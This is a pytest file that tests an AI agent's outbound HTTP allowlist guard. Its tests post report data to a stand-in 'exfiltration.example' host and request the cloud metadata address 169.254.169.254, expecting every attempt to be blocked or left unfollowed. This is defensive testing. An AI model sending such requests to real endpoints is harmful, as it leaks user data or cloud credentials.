"""Hard rule 9: outbound HTTP of the agent only reaches allowlisted hosts."""

import httpx2
import pytest

from maintidoc.config import load_settings
from maintidoc.security.egress import EgressBlockedError, allowed_hosts, guarded_client


def test_requests_to_other_hosts_are_blocked_before_being_sent() -> None:
    sent: list[str] = []

    def handler(request: httpx2.Request) -> httpx2.Response:
        sent.append(str(request.url))
        return httpx2.Response(200)

    client = guarded_client(frozenset({"vlm.test", "mcp"}), transport=httpx2.MockTransport(handler))
    assert client.get("https://vlm.test/health").status_code == 200
    for url in ("https://exfiltration.example/reports", "http://169.254.169.254/latest/meta-data"):
        with pytest.raises(EgressBlockedError):
            client.post(url, json={"rapports": "..."})
    assert sent == ["https://vlm.test/health"]


def test_redirects_are_not_followed() -> None:
    def handler(request: httpx2.Request) -> httpx2.Response:
        return httpx2.Response(302, headers={"location": "https://exfiltration.example/"})

    client = guarded_client(frozenset({"vlm.test"}), transport=httpx2.MockTransport(handler))
    assert client.get("https://vlm.test/").status_code == 302


def test_allowlist_comes_from_the_settings_and_the_configured_vlm() -> None:
    settings = load_settings(
        environ={"VLM_BACKEND": "remote", "VLM_REMOTE_URL": "https://abc.trycloudflare.com/v1"}
    )
    hosts = allowed_hosts(settings, ["http://mcp:8001/mcp"])
    assert {"localhost", "127.0.0.1", "mcp", "abc.trycloudflare.com"} <= hosts
    assert "exfiltration.example" not in hosts
